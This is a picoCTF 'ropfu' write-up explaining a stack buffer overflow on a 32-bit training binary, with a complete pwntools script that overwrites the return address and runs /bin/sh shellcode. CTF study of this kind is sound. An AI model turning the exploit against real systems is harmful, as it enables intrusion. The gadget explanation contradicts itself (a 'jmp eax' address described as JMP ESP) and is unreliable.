---
title: "ropfu"
date: 2026-12-19
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 80
arch: "x86"
format: "ELF"
time: "1.5 hr"
minutes: 90
tags: ["shellcode", "jmp esp", "jmp eax"]
class: ["Buffer overflow"]
---
`file vuln`
![screenshot](/img/crackmes/ropfu/8c369f0dce3ccc472bcce20e24248f75.png)

`checksec vuln`
![screenshot](/img/crackmes/ropfu/15174c97cef6122d7af9364fd6644c1f.png)

the program outputs this at launch:
![screenshot](/img/crackmes/ropfu/a287529ff58e4a73dbf577f2047d8731.png)

found the offset with `cyclic`:
![screenshot](/img/crackmes/ropfu/146810eaf38ecd738f05b5cde28d7d5d.png)


Looking through the ghidra, the only thing we have in main, is a call to `vuln()`, and the only thing `vuln()` does is this:

![screenshot](/img/crackmes/ropfu/a94412552d5dcab66996036e2ce8da51.png)

So, I'm assuming I will use `puts` to display the flag in this challenge, I could not find a " system@" in readelf nor could I find a "/bin/sh" in strings.

Also, this sparks my attention and it is way easier, but, Shellcode. There is a canary but no NX enabled, but we can overflow and so I think we can write to the stack to get `/bin/sh` via shellcode

Even though checksec says Canary found, the vulnerable vuln() function itself doesn't use stack-canary protection. We can verify this in its assembly. Therefore, our 28-byte offset still lets us overwrite EIP. 

Since NX is disabled, we can execute shellcode directly from the stack.

Looking at the registers, EAX contains the address of our input buffer after gets().

We can use a jmp eax gadget to jump back to the beginning of our buffer.

But we also need to reach our shellcode, which is placed AFTER the overwritten return address.

So we'll put a jmp esp instruction at the beginning of our buffer.

Our execution flow becomes:
1. ret → executes our jmp eax gadget.
2. jmp eax → jumps to the beginning of our buffer.
3. jmp esp → jumps to the shellcode after the overwritten EIP.
4. Shellcode → executes /bin/sh.
We can generate the shellcode using Pwntools:
asm(shellcraft.sh())


Finally, we combine everything into one payload and send it.

No need for puts, system, or a libc leak. We're executing shellcode directly.

so via `ROPgadget --binary ./vuln | grep 'jmp eax'` I found this:

![screenshot](/img/crackmes/ropfu/5d575eaea06c3cb2a350eb308c8576e7.png)

and then assembled this pwntools script:

![screenshot](/img/crackmes/ropfu/17f9bdff2f03bbef4ac8f191cf4a74fc.png)

and here it is in action:

![screenshot](/img/crackmes/ropfu/d9e2d12e3d00619c4cf3d4b7d0f29168.png)


Update:

Around 3 hours later, I was not satisfied with the payload that got us the flag because to be frank, it was quite confusing to make, so after a few hours of messing around, I think I managed to come up with the simplest payload possible for this program

```python
from pwn import *

context.binary = elf = ELF('/home/sin/Downloads/ropfu/vuln')
p = process(elf.path)

jmp_eax = 0x08049c94

payload = b'A' * 28
payload += p32(jmp_eax)
payload += asm(shellcraft.sh())

p.recvuntil(b'!')
p.sendline(payload)
p.interactive()
```

it works remotely and locally perfectly, and to simply explain what it does

1. `b'A' * 28`, The padding of 28 A's, let's us get outside of the input buffer that is hardcoded in the program, we found this via `cyclic -l`. **The purpose of this part is to just reach the return address**

2. p32(jmp_eax), and `jmp_eax = 0x08049c94`, this address is intended to point at `JMP ESP` instruction in the vulnerable program, p32 converts it into four bytes, this basically just overwrites the return address, instead of returning wherever the program originally intended to return, we make it return to 0x08049c94. **The purpose of this part is to control where the program goes when the function returns**

3. `asm(shellcraft.sh())` this just generates shellcode that will end up getting shell on the binary, but why do we put it on the end? We jave already overwritten the return address with an address pointing to `JMP ESP`. 
3.1 On 32-bit x86, when the vulnerable function executes RET, the CPU:
FIRST - Takes the overwritten address
SECOND - jumps to that address
THIRD - Advances ESP past the overwritten return address
And so at that point, ESP points to the bytes immediately after the return address, and that is where our shellcode is

![screenshot](/img/crackmes/ropfu/f994fcd44b9ee5ab042f49118f50692a.png)
